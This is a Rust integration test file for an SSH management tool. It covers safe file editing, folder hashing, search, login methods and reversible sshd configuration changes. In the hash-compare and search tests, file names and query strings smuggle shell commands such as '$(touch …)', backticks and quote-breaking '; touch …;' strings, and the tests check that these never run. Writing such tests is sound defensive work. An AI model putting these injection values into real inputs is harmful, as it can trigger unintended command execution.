    assert!(rt.block_on(b.write_text(&SaveRequest { dir: h, name: "a/b", content: "x", seen: seen(&ro), crlf: false, force: true, backup: false })).is_err());
    assert!(rt.block_on(b.write_text(&SaveRequest { dir: h, name: "gone.txt", content: "x", seen: Seen { size: 0, mtime: None }, crlf: false, force: false, backup: false })).is_err());
    assert!(rt.block_on(b.write_text(&SaveRequest { dir: h, name: "gone.txt", content: "created", seen: Seen { size: 0, mtime: None }, crlf: false, force: true, backup: false })).unwrap().saved);
    assert_eq!(std::fs::read_to_string(format!("{h}/gone.txt")).unwrap(), "created");

    // editing a link edits its target and leaves the link a link
    let l = rt.block_on(b.read_text(h, "lnk")).unwrap();
    rt.block_on(b.write_text(&SaveRequest { dir: h, name: "lnk", content: "via link\n", seen: seen(&l), crlf: false, force: false, backup: false })).unwrap();
    assert!(std::fs::symlink_metadata(format!("{h}/lnk")).unwrap().file_type().is_symlink());
    assert_eq!(std::fs::read_to_string(format!("{h}/a.conf")).unwrap(), "via link\n");
    rt.block_on(b.close());
}

#[test]
fn folder_compare_hashes_server_files_read_only_and_never_runs_a_name() {
    use ess_core::hashcmp::{sha256_reader, SKIP_BIG, SKIP_LINK, SKIP_UNREADABLE};
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = &u.sshd.home;
    let pwn = format!("pwned-{}", std::process::id()); // relative: a run `touch` would create it inside the folder
    sh(&format!(
        "cd {h} && mkdir -p cmp/sub && printf 'hello\\n' > 'cmp/a b.txt' && printf 'x\\n' > \"cmp/it's.txt\" && printf 'dash\\n' > cmp/-rf \
         && printf 'dash2\\n' > cmp/- && printf 'back\\n' > 'cmp/back\\slash' && : > cmp/empty && printf 'z\\n' > 'cmp/$(touch {pwn}).txt' \
         && ln -s 'a b.txt' cmp/lnk && truncate -s 257M cmp/big.bin && chown -R {user}: {h}",
        user = u.sshd.user
    ));
    let listing = || Command::new("sh").arg("-c").arg(format!("cd {h}/cmp && ls -lA --time-style=full-iso")).output().unwrap().stdout;
    let before = listing();
    let b = browser(&u, &rt);
    let cmp = format!("{h}/cmp");
    let names: Vec<String> = ["a b.txt", "it's.txt", "-rf", "-", "back\\slash", "empty", "lnk", "big.bin", "sub", "missing", "bad\nname"]
        .iter()
        .map(|s| s.to_string())
        .chain([format!("$(touch {pwn}).txt")])
        .collect();
    let r = rt.block_on(b.sha256_files(&cmp, &names)).unwrap();
    assert_eq!(r.len(), names.len());
    for (res, n) in r.iter().zip(&names) {
        assert_eq!(&res.name, n);
        match n.as_str() {
            "lnk" => assert_eq!(res.note.as_deref(), Some(SKIP_LINK)),
            "big.bin" => assert_eq!(res.note.as_deref(), Some(SKIP_BIG)),
            "sub" | "missing" => assert_eq!(res.note.as_deref(), Some(SKIP_UNREADABLE), "{n}"),
            "bad\nname" => assert!(res.sha256.is_none()),
            _ => {
                let want = sha256_reader(std::fs::File::open(format!("{cmp}/{n}")).unwrap()).unwrap();
                assert_eq!(res.sha256.as_deref(), Some(want.as_str()), "{n:?}: {res:?}");
            }
        }
    }
    assert!(!Path::new(&format!("{h}/cmp/{pwn}")).exists(), "a file name was executed");
    assert!(rt.block_on(b.sha256_files(&format!("{cmp}/empty"), &names)).is_err(), "a file is not a folder");
    assert_eq!(before, listing(), "looking changed something");
    rt.block_on(b.close());
}

#[test]
fn search_finds_names_and_contents_and_never_runs_what_was_typed() {
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = &u.sshd.home;
    let pwn = format!("/tmp/ess-pwn-{}", std::process::id());
    sh(&format!(
        "cd {h} && mkdir -p proj/sub proj/x && printf 'listen 8080;\\n' > proj/App.conf && printf 'hello\\n' > 'proj/sub/app notes.txt' \
         && printf 'q\\n' > \"proj/it's \\\"q\\\".txt\" && printf 'g\\n' > 'proj/glob*star.txt' && printf 'g\\n' > proj/globXstar.txt \
         && printf 'a.b\\n' > proj/dot.txt && printf 'ab\\n' > proj/nodot.txt && printf 'x -v y\\n' > proj/dash.txt \
         && printf 'needle in binary\\0\\n' > proj/bin.dat && printf 'NEEDLE upper\\n' > proj/x/up.txt && ln -s /etc proj/etclink && chown -R {user}: {h}",
        user = u.sshd.user
    ));
    let b = browser(&u, &rt);
    let proj = format!("{h}/proj");
    let name = |q: &str| rt.block_on(b.search(&proj, q, SearchKind::Name)).unwrap();
    let content = |q: &str| rt.block_on(b.search(&proj, q, SearchKind::Content)).unwrap();
    let paths = |r: &ess_ssh::SearchResult| r.hits.iter().map(|x| x.path.strip_prefix(&format!("{proj}/")).unwrap_or(&x.path).to_string()).collect::<Vec<_>>();

    // names: case-insensitive, nested, folders flagged, the folder itself left out
    let r = name("APP");
    assert_eq!(paths(&r), vec!["App.conf", "sub/app notes.txt"], "{r:?}");
    let r = name("sub");
    assert!(r.hits.len() == 1 && r.hits[0].is_dir, "{r:?}");
    // plain text, not patterns / shell syntax
    assert_eq!(paths(&name("it's \"q\"")), vec!["it's \"q\".txt"]);
    assert_eq!(paths(&name("glob*star")), vec!["glob*star.txt"], "a star is a star");
    assert_eq!(paths(&name("*")), vec!["glob*star.txt"]);
    assert!(name("$(touch /tmp/x)").hits.is_empty());
    for evil in [format!("$(touch {pwn})"), format!("`touch {pwn}`"), format!("'; touch {pwn}; '"), format!("\"; touch {pwn}; \"")] {
        for kind in [SearchKind::Name, SearchKind::Content] {
            let r = rt.block_on(b.search(&proj, &evil, kind)).unwrap();
            assert!(r.hits.is_empty(), "{evil}: {r:?}");
        }
    }
    assert!(!Path::new(&pwn).exists(), "typed text was executed");

    // contents: literal, case-insensitive, text files only, line number + snippet, links not followed
    let r = content("listen 8080");
    assert_eq!(paths(&r), vec!["App.conf"]);
    assert_eq!((r.hits[0].line, r.hits[0].snippet.as_deref()), (Some(1), Some("listen 8080;")));
    assert_eq!(paths(&content("a.b")), vec!["dot.txt"], "a dot is a dot");
    assert_eq!(paths(&content("-v")), vec!["dash.txt"], "text starting with a dash is still text");
    assert_eq!(paths(&content("needle")), vec!["x/up.txt"], "case-insensitive, binary file skipped");
    assert!(content("root").hits.is_empty(), "the link to /etc was followed");

    // bad input
    for bad in ["", "   ", "a\nb"] {
        assert!(rt.block_on(b.search(&proj, bad, SearchKind::Name)).is_err(), "{bad:?}");
    }
    assert!(rt.block_on(b.search(&format!("{proj}/App.conf"), "x", SearchKind::Name)).is_err(), "a file is not a folder");
    assert!(rt.block_on(b.search(&format!("{proj}/missing"), "x", SearchKind::Name)).is_err());
    assert!(rt.block_on(b.search(&proj, &"x".repeat(300), SearchKind::Name)).is_err());

    // a long match list is cut and says so
    sh(&format!("cd {h} && mkdir -p many && cd many && i=0; while [ $i -lt 650 ]; do : > m$i; i=$((i+1)); done; chown -R {user}: {h}", user = u.sshd.user));
    let r = rt.block_on(b.search(&format!("{h}/many"), "m", SearchKind::Name)).unwrap();
    assert_eq!(r.hits.len(), ess_ssh::MAX_HITS);
    assert!(r.truncated);
    rt.block_on(b.close());
}

#[test]
fn password_login_works_and_a_wrong_password_is_refused() {
    use ess_core::keys::new_password_entry;
    use ess_core::rotate::RemoteExecutor;
    let Some((sshd, mut data, sid)) = fixture(None) else { return };
    // `extra` comes first in the config, so this overrides the default `PasswordAuthentication no`.
    // Restart with passwords enabled (the fixture's sshd is key-only).
    drop(sshd);
    let key = generate_key("it", 1_700_000_000).unwrap();
    let Some(sshd) = start_sshd_conf(&key.public_openssh, "PasswordAuthentication yes") else { return };
    sh(&format!("echo '{}:Correct-Horse-9' | chpasswd", sshd.user));
    let host_key = rt().block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(5))).unwrap();
    let server = {
        let s = data.server_mut(&sid).unwrap();
        s.port = sshd.port;
        s.user = sshd.user.clone();
        s.host_key_fingerprint = Some(host_key.fingerprint);
        s.clone()
    };
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let good = new_password_entry("pw", "Correct-Horse-9", 1).unwrap();
    let bad = new_password_entry("pw", "wrong-password", 1).unwrap();
    assert!(exec.verify(&server, &good, &[]).is_ok(), "right password logs in");
    assert!(exec.verify(&server, &bad, &[]).is_err(), "wrong password is refused");
}

#[test]
fn sshd_status_without_admin_rights_explains_why_and_still_lists_config_lines() {
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let server = data.server(&sid).unwrap().clone();
    let key = data.key(&server.key_id).unwrap().clone();
    let st = rt().block_on(ess_ssh::sshd_status(&server, &key, &[], None, Timeouts::default())).unwrap();
    // The throw-away user is no sudoer (and the test box may not even have sudo).
    assert!(
        matches!(st.admin, ess_ssh::Admin::NoSudo | ess_ssh::Admin::NeedPassword | ess_ssh::Admin::Failed(_)),
        "{:?}",
        st.admin
    );
    assert!(st.effective.is_none());
    assert!(st.sshd_path.as_deref().is_some_and(|p| p.ends_with("sshd")), "{:?}", st.sshd_path);
    assert!(st.version.as_deref().is_some_and(|v| v.starts_with("OpenSSH")), "{:?}", st.version);
}

// ---- changing sshd settings ----------------------------------------------------------------

struct ChangeFx {
    sshd: Sshd,
    server: ess_core::model::Server,
    key: ess_core::model::KeyEntry,
    paths: ess_ssh::SshdPaths,
}

const SUDO_PW: &str = "Sudo-pass-1";

/// A sshd that still allows password login, a user who may `sudo` (with a password), the user's key
/// in the vault and `SshdPaths` pointing at the throw-away sshd's own config.
fn change_fixture() -> Option<ChangeFx> {
    change_fixture_with("PasswordAuthentication yes")
}

fn change_fixture_with(extra: &str) -> Option<ChangeFx> {
    let key = generate_key("it", 1_700_000_000).unwrap();
    let sshd = start_sshd_conf(&key.public_openssh, extra)?;
    sh(&format!("echo '{}:{SUDO_PW}' | chpasswd", sshd.user));
    std::fs::write(format!("/etc/sudoers.d/ess-test-{}", sshd.user), format!("{} ALL=(ALL) ALL\n", sshd.user)).unwrap();
    sh(&format!("chmod 440 /etc/sudoers.d/ess-test-{}", sshd.user));
    let d = sshd._dir.path().display().to_string();
    let host_key = rt().block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(5))).unwrap();
    let mut data = VaultData::default();
    let kid = data.add_key(key.clone());
    let sid = data
        .add_server(NewServer { name: "local".into(), host: "127.0.0.1".into(), port: sshd.port, user: sshd.user.clone(), key_id: kid, tags: vec![], authorized_options: None })
        .unwrap();
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some(host_key.fingerprint);
    let server = data.server(&sid).unwrap().clone();
    let paths = ess_ssh::SshdPaths {
        conf: format!("{d}/sshd_config"),
        dropin_dir: format!("{d}/sshd_config.d"),
        backup_dir: format!("{d}/ess-backup"),
        sshd_args: format!("-f {d}/sshd_config"),
        reload_pidfile: format!("{d}/sshd.pid"),
        restore_after_secs: restore_secs(),
    };
    Some(ChangeFx { sshd, server, key, paths })
}

fn password_login_works(fx: &ChangeFx, pw: &str) -> bool {
    use ess_core::keys::new_password_entry;
    use ess_core::rotate::RemoteExecutor;
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    exec.verify(&fx.server, &new_password_entry("pw", pw, 1).unwrap(), &[]).is_ok()
}

/// After a reload sshd re-executes itself and refuses connections for a moment: wait until it has
/// accepted twice in a row before the test talks to it directly.
fn settle(fx: &ChangeFx) {
    let mut good = 0;
    for _ in 0..100 {
        if std::net::TcpStream::connect(("127.0.0.1", fx.server.port)).is_ok() { good += 1 } else { good = 0 }
        if good >= 2 { return; }
        std::thread::sleep(Duration::from_millis(100));
    }
}

fn dropin(fx: &ChangeFx) -> String {
    common::ess_written(&fx.paths.conf, &fx.paths.dropin_dir).unwrap_or_default()
}

#[test]
fn turning_password_login_off_is_checked_confirmed_and_can_be_reverted() {
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    assert!(password_login_works(&fx, SUDO_PW), "password login is on at the start");
    let t = Timeouts::default();
    let go = |change, pw: Option<&str>| {
        rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], pw, change, t)).unwrap()
    };

    // No sudo password: nothing happens.
    let r = go(SshdChange::PasswordLoginOff, None);
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    let r = go(SshdChange::PasswordLoginOff, Some("wrong-password"));
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(dropin(&fx).is_empty() && password_login_works(&fx, SUDO_PW));

    // The real thing.
    let r = go(SshdChange::PasswordLoginOff, Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let conf = dropin(&fx);
    assert!(conf.contains("PasswordAuthentication no") && conf.contains("EasySecureSSH"), "{conf}");
    assert!(!password_login_works(&fx, SUDO_PW), "passwords no longer get in");
    // ... and the key still does, over a fresh connection.
    let st = rt().block_on(ess_ssh::sshd_status(&fx.server, &fx.key, &[], Some(SUDO_PW), t)).unwrap();
    assert!(matches!(st.admin, ess_ssh::Admin::Sudo), "{:?}", st.admin);

    // Root login off is added to the same file without losing the first change.
    let r = go(SshdChange::RootLoginOff, Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let conf = dropin(&fx);
    assert!(conf.contains("PasswordAuthentication no") && conf.contains("PermitRootLogin no"), "{conf}");
    assert_eq!(conf.matches("PermitRootLogin").count(), 1);

    // Revert: back to what it was.
    let r = go(SshdChange::Revert, Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(dropin(&fx).is_empty());
    assert!(password_login_works(&fx, SUDO_PW), "password login is back");
}

#[test]
fn a_change_that_breaks_the_login_check_is_rolled_back() {
    use ess_core::keys::new_password_entry;
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    // Verify with a credential that cannot log in: stands in for "the new settings locked us out".
    let bogus = new_password_entry("bogus", "not-the-password", 1).unwrap();
    let r = rt()
        .block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, Some(&bogus), &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, t))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::RolledBack, "{r:?}");
    assert!(dropin(&fx).is_empty(), "drop-in removed again");
    settle(&fx);
    assert!(password_login_works(&fx, SUDO_PW), "old settings are live again");
    settle(&fx);
    // A new attempt is possible right away (no stale 'pending' marker).
    let r = rt()
        .block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, t))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
}

#[test]
fn the_server_restores_the_old_settings_by_itself_when_nobody_confirms() {
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let r = rt()
        .block_on(ess_ssh::sshd_apply_unconfirmed(&fx.paths, &fx.server, &fx.key, &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, t))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::AutoRestorePending, "{r:?}");
    assert!(dropin(&fx).contains("PasswordAuthentication no"));
    settle(&fx);
    assert!(!password_login_works(&fx, SUDO_PW), "the unconfirmed change is live");
    settle(&fx);
    // A second change is refused while one is pending.
    let r2 = rt()
        .block_on(ess_ssh::sshd_apply_unconfirmed(&fx.paths, &fx.server, &fx.key, &[], Some(SUDO_PW), SshdChange::RootLoginOff, t))
        .unwrap();
    assert_eq!(r2.outcome, ChangeOutcome::NotApplied, "{r2:?}");
    // The server's own timer (4 s in this test) puts everything back.
    let mut back = false;
    for _ in 0..40 {
        std::thread::sleep(Duration::from_millis(250));
        if dropin(&fx).is_empty() && password_login_works(&fx, SUDO_PW) {
            back = true;
            break;
        }
    }
    assert!(back, "settings were not restored by the server's timer");
}

#[test]
fn a_setting_that_another_line_overrides_is_not_pretended_to_work() {
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    // A Match block later does not matter here; what matters is "first value wins": put a line
    // *before* the Include, so the drop-in cannot win.
    let conf = std::fs::read_to_string(&fx.paths.conf).unwrap();
    if !conf.starts_with("Include ") {
        // without `Include` the app writes at the top of the main file, where no line comes before it
        return;
    }
    std::fs::write(&fx.paths.conf, format!("PermitRootLogin yes\n{conf}")).unwrap();
    let r = rt()
        .block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), SshdChange::RootLoginOff, Timeouts::default()))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(dropin(&fx).is_empty(), "nothing left behind");
}

#[test]
fn a_broken_config_is_left_alone() {
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    let conf = std::fs::read_to_string(&fx.paths.conf).unwrap();
    std::fs::write(&fx.paths.conf, format!("{conf}\nThisIsNotAnOption yes\n")).unwrap();
    let r = rt()
        .block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, Timeouts::default()))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(dropin(&fx).is_empty());
}

#[test]
fn lockout_combinations_are_refused_before_touching_anything() {
    use ess_core::keys::new_password_entry;
    use ess_ssh::SshdChange;
    let Some(fx) = change_fixture() else { return };
    let pw = new_password_entry("pw", SUDO_PW, 1).unwrap();
    let t = Timeouts::default();
    let e = rt().block_on(ess_ssh::sshd_change(&fx.server, &pw, &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, t));
    assert!(e.is_err(), "cannot turn passwords off while logging in with one");
    let mut as_root = fx.server.clone();
    as_root.user = "root".into();
    let e = rt().block_on(ess_ssh::sshd_change(&as_root, &fx.key, &[], Some(SUDO_PW), SshdChange::RootLoginOff, t));
    assert!(e.is_err(), "cannot block root while logging in as root");
}

#[test]
fn a_password_server_can_be_converted_to_a_key_and_then_lose_password_login() {
    use ess_core::keys::{authorized_line, new_password_entry};
    use ess_core::rotate::RemoteExecutor;
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(mut fx) = change_fixture() else { return };
    let pw = new_password_entry("pw", SUDO_PW, 1).unwrap();
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let t = Timeouts::default();
    // The fixture's authorized_keys holds fx.key; empty it, so only the password gets in.
    std::fs::write(format!("{}/.ssh/authorized_keys", fx.sshd.home), "").unwrap();
    assert!(exec.verify(&fx.server, &fx.key, &[]).is_err(), "the key does not work yet");
    assert!(exec.verify(&fx.server, &pw, &[]).is_ok());

    // 1. install a fresh key over the password login, 2. prove it works.
    let new = generate_key("converted", 1_800_000_000).unwrap();
    exec.authorize(&fx.server, &pw, &[], &authorized_line(&new.public_openssh, None).unwrap()).unwrap();
    exec.verify(&fx.server, &new, &[]).unwrap();
    assert!(authorized(&fx.sshd).contains(&key_blob(&new.public_openssh).unwrap()));

    // 3. with the key as the login, password login can be switched off.
    fx.key = new;
    let r = rt()
        .block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), SshdChange::PasswordLoginOff, t))
        .unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(exec.verify(&fx.server, &pw, &[]).is_err(), "password refused");
    assert!(exec.verify(&fx.server, &fx.key, &[]).is_ok(), "key accepted");

    // A failed conversion can remove the key it just added, even when the login is a password
    // (revoking must not trip over the password entry having no public key).
    let extra = generate_key("extra", 1).unwrap();
    let blob = key_blob(&extra.public_openssh).unwrap();
    exec.authorize(&fx.server, &fx.key, &[], &authorized_line(&extra.public_openssh, None).unwrap()).unwrap();
    rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), SshdChange::Revert, t)).unwrap();
    exec.revoke(&fx.server, &pw, &[], &blob).unwrap();
    assert!(!authorized(&fx.sshd).contains(&blob));
}

#[test]
fn how_one_account_may_log_in_is_written_checked_and_taken_back() {
    use ess_ssh::{ChangeOutcome, LoginMethod, SshdChange, SshdPlan};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let go = |change: SshdPlan| rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), change, t)).unwrap();
    let one = |u: &str, m: Option<LoginMethod>| SshdPlan::login_method(u, m).unwrap();
    let count = |text: &str, what: &str| text.matches(what).count();

    // two accounts, two different ways; each `sshd -T -C user=…` must show it (the change checks that itself)
    let r = go(one("ghost", Some(LoginMethod::Key)));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let r = go(one("other", Some(LoginMethod::Both)));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let file = dropin(&fx);
    assert!(file.contains("# ESS-LOGIN-BEGIN") && file.contains("# ESS-LOGIN-END"), "{file}");
    assert!(file.contains("# ess-login ghost key\nMatch User ghost\n    PubkeyAuthentication yes\n    PasswordAuthentication no"), "{file}");
    assert!(file.contains("Match User other\n    PubkeyAuthentication yes\n    PasswordAuthentication yes") && file.contains("AuthenticationMethods publickey,password"), "{file}");

    // changing one account rewrites only its block
    let r = go(one("ghost", Some(LoginMethod::Password)));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let file = dropin(&fx);
    assert_eq!(count(&file, "Match User ghost"), 1, "{file}");
    assert!(file.contains("# ess-login ghost password") && !file.contains("# ess-login ghost key"), "{file}");
    assert!(file.contains("# ess-login other both"), "the other account is left alone: {file}");

    // a plain setting made afterwards never ends up inside a Match block
    let r = go(SshdPlan::for_settings(&[("MaxAuthTries".to_string(), "3".to_string())]).unwrap());
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let file = dropin(&fx);
    assert!(file.find("MaxAuthTries 3").unwrap() < file.find("Match User ghost").unwrap(), "{file}");
    assert!(file.contains("# ess-login other both"), "{file}");

    // taking the accounts back to the server's own settings
    let r = go(one("ghost", None));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let file = dropin(&fx);
    assert!(!file.contains("Match User ghost") && file.contains("Match User other"), "{file}");
    let r = go(one("other", None));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let file = dropin(&fx);
    assert!(!file.contains("ESS-LOGIN") && !file.contains("Match User") && file.contains("MaxAuthTries 3"), "{file}");

    // the account the app itself uses may not be shut out
    let err = rt().block_on(ess_ssh::sshd_login_method(&fx.server, &fx.key, &[], Some(SUDO_PW), &fx.server.user, Some(LoginMethod::Password), t));
    assert!(err.is_err(), "{err:?}");
    assert!(LoginMethod::Key.lets_in(true) && !LoginMethod::Key.lets_in(false) && LoginMethod::Password.lets_in(false) && LoginMethod::Either.lets_in(true) && !LoginMethod::Both.lets_in(true));
    let r = go(SshdPlan::from(SshdChange::Revert));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
}

#[test]
fn hand_edited_settings_are_written_checked_and_taken_back() {
    use ess_ssh::{ChangeOutcome, SshdChange, SshdPlan};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let go = |change: SshdPlan, pw: Option<&str>| rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], pw, change, t)).unwrap();
    let plan = |v: &[(&str, &str)]| SshdPlan::for_settings(&v.iter().map(|(k, x)| (k.to_string(), x.to_string())).collect::<Vec<_>>()).unwrap();

    // Several values at once, one number and one word; the server's own `sshd -T` must show them.
    let r = go(plan(&[("MaxAuthTries", "3"), ("X11Forwarding", "no"), ("ClientAliveInterval", "120")]), Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let file = dropin(&fx);
    assert!(file.contains("MaxAuthTries 3") && file.contains("X11Forwarding no") && file.contains("ClientAliveInterval 120"), "{file}");
    settle(&fx);

    // A second edit keeps the first one's lines and replaces only the value it names.
    let r = go(plan(&[("MaxAuthTries", "5"), ("PermitEmptyPasswords", "no")]), Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let file = dropin(&fx);
    assert!(file.contains("MaxAuthTries 5") && !file.contains("MaxAuthTries 3") && file.contains("X11Forwarding no") && file.contains("PermitEmptyPasswords no"), "{file}");
    settle(&fx);

    // Without administrator rights nothing is written.
    let before = dropin(&fx);
    let r = go(plan(&[("MaxAuthTries", "2")]), None);
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert_eq!(dropin(&fx), before);

    // Revert still removes the whole file.
    let r = go(SshdPlan::from(SshdChange::Revert), Some(SUDO_PW));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(dropin(&fx).is_empty());
}

#[test]
fn password_login_falls_back_to_keyboard_interactive_when_only_pam_asks() {
    use ess_core::keys::new_password_entry;
    use ess_core::rotate::RemoteExecutor;
    // `PasswordAuthentication no` + PAM keyboard-interactive: the plain `password` method is refused
    // and the password has to be typed into PAM's prompt - what many Debian/Ubuntu servers do.
    // (an sshd built without PAM, like Alpine's, has no such prompt)
    if Command::new("/usr/sbin/sshd").args(["-T", "-o", "UsePAM=yes"]).output().is_ok_and(|o| String::from_utf8_lossy(&o.stderr).contains("Unsupported option UsePAM")) {
        eprintln!("SKIP: this sshd has no PAM");
        return;
    }
    let key = generate_key("it", 1_700_000_000).unwrap();
    let Some(sshd) = start_sshd_conf(&key.public_openssh, "UsePAM yes\nKbdInteractiveAuthentication yes\nPasswordAuthentication no") else { return };
    sh(&format!("echo '{}:Correct-Horse-9' | chpasswd", sshd.user));
    let host_key = rt().block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(5))).unwrap();
    let mut data = VaultData::default();
    let kid = data.add_key(key);
    let sid = data
        .add_server(NewServer { name: "pam".into(), host: "127.0.0.1".into(), port: sshd.port, user: sshd.user.clone(), key_id: kid, tags: vec![], authorized_options: None })
        .unwrap();
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some(host_key.fingerprint);
    let server = data.server(&sid).unwrap().clone();
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    assert!(exec.verify(&server, &new_password_entry("pw", "Correct-Horse-9", 1).unwrap(), &[]).is_ok(), "PAM prompt answered");
    assert!(exec.verify(&server, &new_password_entry("pw", "wrong", 1).unwrap(), &[]).is_err());
}

#[test]
fn password_login_and_root_login_can_be_switched_back_on() {
    use ess_ssh::{ChangeOutcome, SshdChange};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let go = |change| rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), change, t)).unwrap();
    assert_eq!(go(SshdChange::PasswordLoginOff).outcome, ChangeOutcome::Applied);
    assert!(!password_login_works(&fx, SUDO_PW));
    let r = go(SshdChange::PasswordLoginOn);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(password_login_works(&fx, SUDO_PW), "password login is back on");
    assert_eq!(dropin(&fx).matches("PasswordAuthentication").count(), 1, "{}", dropin(&fx));

    assert_eq!(go(SshdChange::RootLoginOff).outcome, ChangeOutcome::Applied);
    let r = go(SshdChange::RootLoginKeyOnly);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let conf = dropin(&fx);
    // (OpenSSH before 7.0 is written the old name)
    let key_only = conf.contains("PermitRootLogin prohibit-password") || conf.contains("PermitRootLogin without-password");
    assert!(key_only && !conf.contains("PermitRootLogin no"), "{conf}");
}

/// The recorder behind "기록 켜기": refused without administrator rights, installed with a first line written by its
/// own account, read back as a history, and removed without a trace. Where the machine has nothing that could run it
/// every minute (no systemd, no running cron) the install says so in plain words and leaves nothing behind.
#[test]
fn the_recorder_is_installed_read_and_removed_cleanly_or_refused_where_nothing_can_run_it() {
    use ess_ssh::Admin;
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let status = || rt().block_on(ess_ssh::rec_status(&fx.server, &fx.key, &[], t)).unwrap();
    let remove = |keep: bool| rt().block_on(ess_ssh::rec_remove(&fx.server, &fx.key, &[], Some(SUDO_PW), keep, t)).unwrap();
    let user_exists = || std::process::Command::new("id").arg("ess-rec").output().map(|o| o.status.success()).unwrap_or(false);
    remove(false);
    let st = status();
    assert!(!st.installed && st.sched.is_empty() && !user_exists(), "{st:?}");
    // no rights: nothing happens
    let r = rt().block_on(ess_ssh::rec_install(&fx.server, &fx.key, &[], None, t)).unwrap();
    assert!(!r.ok && matches!(r.admin, Admin::NeedPassword), "{r:?}");
    let r = rt().block_on(ess_ssh::rec_install(&fx.server, &fx.key, &[], Some("wrong"), t)).unwrap();
    assert!(!r.ok && matches!(r.admin, Admin::WrongPassword));
    assert!(!status().installed && !user_exists());
    let r = rt().block_on(ess_ssh::rec_install(&fx.server, &fx.key, &[], Some(SUDO_PW), t)).unwrap();
    if st.can == "none" {
        assert!(!r.ok && r.detail.contains("cron"), "{r:?}");
        assert!(!status().installed && !user_exists() && !std::path::Path::new("/usr/local/bin/ess-rec").exists(), "a refused install leaves nothing");
        eprintln!("recorder: this machine has no systemd/cron running, only the refusal was checked");
        return;
    }
    assert!(r.ok && r.first && r.sched == st.can, "{r:?}");
    assert!(user_exists() && std::path::Path::new("/usr/local/bin/ess-rec").exists());
    let (st2, h) = rt().block_on(ess_ssh::rec_history(&fx.server, &fx.key, &[], 1, t)).unwrap();
    assert!(st2.installed && st2.user && st2.sched == st.can && st2.files >= 1 && st2.bytes > 0, "{st2:?}");
